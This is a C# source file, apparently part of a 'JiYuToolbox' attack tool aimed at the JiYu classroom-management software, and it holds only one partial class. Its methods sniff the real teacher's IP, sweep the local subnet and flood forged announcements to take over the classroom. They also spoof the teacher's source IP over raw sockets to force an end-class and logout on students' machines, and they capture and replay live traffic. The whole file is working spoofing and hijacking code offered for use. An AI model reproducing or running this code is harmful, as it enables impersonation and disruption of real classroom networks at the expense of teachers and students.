using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Runtime.InteropServices;

namespace JiYuToolbox
{
    public partial class TeacherSimCore
    {
        public int TakeOverClassroom(int rounds = 6, int intervalMs = 300)
        {
            if (!runningFlag) { Log("[接管] 模拟器未启动"); return 0; }
            if (silentMode)
            {
                Log("[接管] 静默模式已开启，接管课堂必然会把真实教师踢下线；请先关闭顶部“静默”按钮再接管");
                return 0;
            }
            int ch; string ip;
            lock (realLock) { ch = realChannel > 0 ? realChannel : ChannelId; ip = realTeacherIp; }
            if (ch != ChannelId)
            {
                Log("[接管] 侦测到真实教师频道 " + ch + (string.IsNullOrEmpty(ip) ? "" : "（" + ip + "）") + "，切换到该频道");
                SetChannel(ch);
                if (!runningFlag) return 0;
            }
            else
            {
                Log("[接管] 以本机身份在频道 " + ch + " 抢占宣告" +
                    (string.IsNullOrEmpty(ip) ? "" : "（真实教师 " + ip + "）"));
            }

            var mainT = BuildTargets(MCAST, PORT);
            var discT = BuildTargets(MCAST, DISC_PORT);
            List<string> ips = new List<string>();
            lock (studentsLock) ips.AddRange(Students.Keys);
            int sent = 0;
            for (int r = 0; r < rounds && runningFlag; r++)
            {
                byte[] oonc = BuildOonc(), nanc = BuildNanc(), canc = BuildCanc();
                foreach (var t in mainT) { try { sock.SendTo(oonc, t); sent++; } catch { } }
                foreach (var t in discT)
                {
                    try { sock.SendTo(oonc, t); sent++; } catch { }
                    try { sock.SendTo(nanc, t); sent++; } catch { }
                    try { sock.SendTo(canc, t); sent++; } catch { }
                }
                foreach (string s in ips)
                {
                    var a = new IPEndPoint(IPAddress.Parse(s), PORT);
                    var b = new IPEndPoint(IPAddress.Parse(s), DISC_PORT);
                    try { sock.SendTo(oonc, a); sent++; } catch { }
                    try { sock.SendTo(nanc, a); sent++; } catch { }
                    try { sock.SendTo(canc, a); sent++; } catch { }
                    try { sock.SendTo(nanc, b); sent++; } catch { }
                    try { sock.SendTo(canc, b); sent++; } catch { }
                }
                Thread.Sleep(Math.Max(50, intervalMs));
            }
            Log("[接管] 已发送 " + sent + " 个抢占宣告；开始本网段单播扫描 + 持续高频抢占");
            int swept = SweepSubnet();
            StartHijack(20);
            return sent + swept;
        }

        public bool WaitForRealTeacher(int seconds)
        {
            if (seconds <= 0) seconds = 1;
            for (int i = 0; i < seconds; i++)
            {
                lock (realLock) if (realTeacherFound && realTeacherIp.Length > 0) return true;
                if (i == 0) Log("[嗅探] 正在自动获取教师端 IP（监听本网段宣告，最多 " + seconds + " 秒）...");
                Thread.Sleep(1000);
            }
            lock (realLock) return realTeacherFound && realTeacherIp.Length > 0;
        }

        public int ForceEndClass(int seconds = 3)
        {
            if (!runningFlag) { Log("[下课] 模拟器未启动"); return 0; }
            string tip; int discPort, sessPort, rch;
            lock (realLock)
            {
                tip = realTeacherFound ? realTeacherIp : "";
                discPort = realDiscPort > 0 ? realDiscPort : DISC_PORT;
                sessPort = realSessPort > 0 ? realSessPort : SPORT;
                rch = realChannel > 0 ? realChannel : ChannelId;
            }
            if (tip.Length == 0)
            {
                Log("[下课] 未嗅探到真实教师 IP，无法伪造其身份；请保持真实教师端开启并等 3~5 秒再试");
                return 0;
            }

            SweepSubnet();
            Thread.Sleep(600);
            List<KeyValuePair<string, byte[]>> peers = KickPeers(tip);
            Log("[下课] 伪造教师 " + tip + " 下发结束课堂序列（目标 " + peers.Count + " 台：" +
                string.Join(",", peers.ConvertAll(delegate(KeyValuePair<string, byte[]> kv) { return kv.Key; }).ToArray()) + "）");
            RawUdp raw = GetRaw();
            if (raw == null) Log("[下课] 原始套接字不可用（需管理员），降级为本机身份发送——学生端大概率忽略");

            int total = 0, round = 0;
            DateTime until = DateTime.Now.AddSeconds(Math.Max(1, seconds));
            while (DateTime.Now < until && runningFlag)
            {
                total += KickRound(tip, discPort, sessPort, rch, raw, round < 3);
                round++;
                Thread.Sleep(120);
            }
            if (total == 0) Log("[下课] 未发出任何报文（ARP 表里没有可踢目标）");
            else Log("[下课] 已发送 " + total + " 个报文" + (raw != null ? "（源 IP 伪造为 " + tip + "）" : "") + "，开始抢占接入");

            fnxtUntil = DateTime.Now.AddSeconds(30);
            if (rch != ChannelId)
            {
                Log("[接管] 切到真实教师频道 " + rch + "（本机 " + ChannelId + "）");
                SetChannel(rch);
                if (!runningFlag) return total;
            }
            if (!silentMode) StartHijack(30);
            else Log("[静默] 跳过抢占宣告（否则会把真实教师顶下线）；结束课堂序列已按真实教师身份发出");
            return total;
        }

        List<KeyValuePair<string, byte[]>> KickPeers(string tip)
        {
            var map = new Dictionary<string, byte[]>();
            foreach (var kv in ArpPeers(tip)) map[kv.Key] = kv.Value;
            var seen = new List<string>();
            lock (studentsLock)
            {
                seen.AddRange(seenPeers);
                foreach (var k in Students.Keys) seen.Add(k);
                foreach (var k in Students.Keys) map.Remove(k);
            }
            foreach (string s in seen)
            {
                if (s == LocalIp || s == tip || map.ContainsKey(s)) continue;
                byte[] m = ArpMac(s);
                if (m != null) map[s] = m;
            }
            return new List<KeyValuePair<string, byte[]>>(map);
        }

        RawUdp GetRaw()
        {
            string tip;
            lock (realLock) tip = realTeacherFound ? realTeacherIp : "";
            if (tip.Length == 0 || tip == LocalIp) return null;
            lock (rawLock)
            {
                if (rawKick == null)
                {
                    try { rawKick = new RawUdp(LocalIp); }
                    catch (Exception e) { Log("[下课] 原始套接字创建失败（需管理员权限）：" + e.Message); }
                }
                return rawKick;
            }
        }

        int KickRound(string tip, int discPort, int sessPort, int rch, RawUdp raw, bool withLogo)
        {
            int sent = 0;
            List<KeyValuePair<string, byte[]>> peers = KickPeers(tip);
            if (peers.Count == 0) return 0;
            var macs = new List<byte[]>();
            foreach (var kv in peers) macs.Add(kv.Value);
            byte[] tq = realTqncPkt ?? BuildTqnc();
            byte[] fxAll = BuildFnxt(tip, macs);
            if (fxAll == null) return 0;
            string sessGroup = ChannelMcast(rch);

            SendKick(tq, MCAST, DISC_PORT, discPort, raw, tip, ref sent);
            Thread.Sleep(30);
            SendKick(fxAll, MCAST, DISC_PORT, discPort, raw, tip, ref sent);

            foreach (var kv in peers)
            {
                byte[] fx = BuildFnxt(tip, new List<byte[]> { kv.Value });
                SendKick(tq, kv.Key, DISC_PORT, discPort, raw, tip, ref sent);
                Thread.Sleep(30);
                SendKick(fx, kv.Key, DISC_PORT, discPort, raw, tip, ref sent);
            }
            if (withLogo)
            {
                byte[] lo = BuildLogout();
                SendKick(lo, sessGroup, SPORT, sessPort, raw, tip, ref sent);
                foreach (var kv in peers) SendKick(lo, kv.Key, SPORT, sessPort, raw, tip, ref sent);
            }
            return sent;
        }

        void SendKick(byte[] pkt, string dstIp, int dstPort, int srcPort, RawUdp raw, string tip, ref int sent)
        {
            if (pkt == null) return;
            if (raw != null)
            {
                try { raw.Send(tip, srcPort, dstIp, dstPort, pkt); sent++; }
                catch { }
                return;
            }
            try { sock.SendTo(pkt, new IPEndPoint(IPAddress.Parse(dstIp), dstPort)); sent++; } catch { }
        }

        public int SweepSubnet()
        {
            if (!runningFlag) return 0;
            string[] p = LocalIp.Split('.');
            if (p.Length != 4) return 0;
            int me;
            if (!int.TryParse(p[3], out me)) return 0;

            if (silentMode)
            {
                byte[] probe = new byte[] { 0 };
                int n = 0;
                for (int h = 1; h < 255; h++)
                {
                    if (h == me) continue;
                    try
                    {
                        IPAddress ia;
                        if (!IPAddress.TryParse(p[0] + "." + p[1] + "." + p[2] + "." + h, out ia)) continue;
                        sock.SendTo(probe, new IPEndPoint(ia, 9));
                        n++;
                    }
                    catch { }
                    if ((h & 31) == 0) Thread.Sleep(5);
                }
                Log("[静默] ARP 探测已发出（" + n + " 台，不含任何教师宣告）");
                return n;
            }
            byte[] oonc = BuildOonc(), nanc = BuildNanc(), canc = BuildCanc();
            byte[] sinc = protocolMode >= ProtocolMode.V2022 ? BuildSinc() : null;
            int sent = 0;
            for (int h = 1; h < 255; h++)
            {
                if (h == me) continue;
                IPAddress ia;
                if (!IPAddress.TryParse(p[0] + "." + p[1] + "." + p[2] + "." + h, out ia)) continue;
                IPEndPoint a = new IPEndPoint(ia, PORT);
                IPEndPoint b = new IPEndPoint(ia, DISC_PORT);
                try { sock.SendTo(oonc, b); sock.SendTo(nanc, b); sock.SendTo(canc, b); if (sinc != null) sock.SendTo(sinc, b); sock.SendTo(oonc, a); sent += 4; }
                catch { }
                if ((h & 31) == 0) Thread.Sleep(5);
            }
            Log("[扫描] 本网段 " + p[0] + "." + p[1] + "." + p[2] + ".x 单播发现包已发出（" + sent + " 个）");
            return sent;
        }

        public void StartHijack(int seconds)
        {
            if (!runningFlag) return;
            hijackUntil = DateTime.Now.AddSeconds(Math.Max(1, seconds));
            hijackActive = true;
            Log("[接管] 高频抢占启动（" + seconds + " 秒，间隔 80ms，压过真实教师的宣告）");
        }

        public void StopHijack()
        {
            if (!hijackActive) return;
            hijackActive = false;
            Log("[接管] 高频抢占已手动停止");
        }

        public void StartReplayTakeover(int listenSeconds, int rounds, int intervalMs)
        {
            if (!runningFlag) { Log("[重放] 模拟器未启动，无法执行重放接管"); return; }
            Thread th = new Thread(delegate()
            {
                try
                {
                    lock (replayLock) replayCache.Clear();
                    replayCapture = true;
                    Log("[重放] 学习阶段 " + listenSeconds + " 秒，正在捕获现场报文...");
                    Thread.Sleep(listenSeconds * 1000);
                    replayCapture = false;

                    List<ReplayPacket> snapshot;
                    lock (replayLock) snapshot = new List<ReplayPacket>(replayCache);
                    Log("[重放] 捕获到 " + snapshot.Count + " 种报文，开始重放 " + rounds + " 轮");

                    if (snapshot.Count > 0)
                    {
                        var bcast = BuildTargets(MCAST, PORT);
                        bcast.AddRange(BuildTargets(TEACHER_GROUP, TEACHER_PORT));
                        for (int r = 0; r < rounds && runningFlag; r++)
                        {
                            List<string> ips;
                            lock (studentsLock) ips = new List<string>(Students.Keys);
                            foreach (var p in snapshot)
                            {
                                if (!runningFlag) break;
                                try { sock.SendTo(p.Data, p.Target); } catch { }
                                foreach (var t in bcast) { try { sock.SendTo(p.Data, t); } catch { } }
                                foreach (var ip in ips) { try { sock.SendTo(p.Data, new IPEndPoint(IPAddress.Parse(ip), PORT)); } catch { } }
                                Thread.Sleep(8);
                            }
                            Thread.Sleep(Math.Max(0, intervalMs));
                        }
                        Log("[重放] 重放完成，学生端应已回落未登录，开始重新宣告接管");
                    }
                    else
                    {
                        Log("[重放] 未捕获到现场报文（无教师端/学生端活动），直接重新宣告");
                    }

                    RescanStudents();
                }
                catch (Exception e) { Log("[重放] 异常：" + e.Message); }
            });
            th.IsBackground = true;
            th.Start();
        }

        static bool IsStudentMagic(uint mag)
        {
            return mag == M_LOGI || mag == M_MESS || mag == M_KACA
                || mag == M_DENT || mag == M_LANT;
        }

        void RegisterFromTraffic(string sip, uint mag)
        {
            if (!IsStudentMagic(mag)) return;

            bool isTeacher = false;
            lock (realLock) isTeacher = realTeacherFound && sip == realTeacherIp;
            if (isTeacher) return;

            lock (studentsLock) seenPeers.Add(sip);

            if (mag != M_LOGI) return;
            bool known;
            lock (studentsLock) known = Students.ContainsKey(sip);
            if (known) return;
            ThreadPool.QueueUserWorkItem(delegate { try { HandleLogin(sip); } catch { } });
        }

        public void RescanStudents()
        {
            if (!runningFlag) { Log("[刷新] 模拟器未启动，无法刷新学生"); return; }
            if (silentMode)
            {

                Log("[刷新] 静默模式下不发送宣告；现有列表保留，新学生依赖现场报文被动发现");
                return;
            }
            lock (studentsLock) Students.Clear();
            Log("[刷新] 已清空学生列表，正在重新探测...");
            Thread th = new Thread(delegate()
            {
                for (int i = 0; i < 3 && runningFlag; i++)
                {
                    try
                    {
                        var targets = BuildTargets(MCAST, PORT);
                        targets.AddRange(BuildTargets(TEACHER_GROUP, TEACHER_PORT));
                        var sessTargets = BuildTargets(SMCAST, SPORT);
                        var discTargets = BuildTargets(MCAST, DISC_PORT);
                        SendToTargets(sock, BuildOonc(), targets, "OONC");
                        SendToTargets(sock, BuildTqnc(), targets, "TQNC");
                        if (UseV6)
                        {
                            SendToTargets(sock, BuildNanc(), targets, "NANC");
                            SendToTargets(sock, BuildCanc(), targets, "CANC");
                            SendToTargets(sock, BuildNanc(), sessTargets, "NANC(session)");
                            SendToTargets(sock, BuildOonc(), sessTargets, "OONC(session)");
                            SendToTargets(sock, BuildNanc(), discTargets, "NANC(disc)");
                            SendToTargets(sock, BuildCanc(), discTargets, "CANC(disc)");
                        }
                    }
                    catch { }
                    Thread.Sleep(1200);
                }

                try { SweepSubnet(); } catch { }
                Log("[刷新] 探测完成，等待学生端响应");
            });
            th.IsBackground = true;
            th.Start();
        }
    }
}
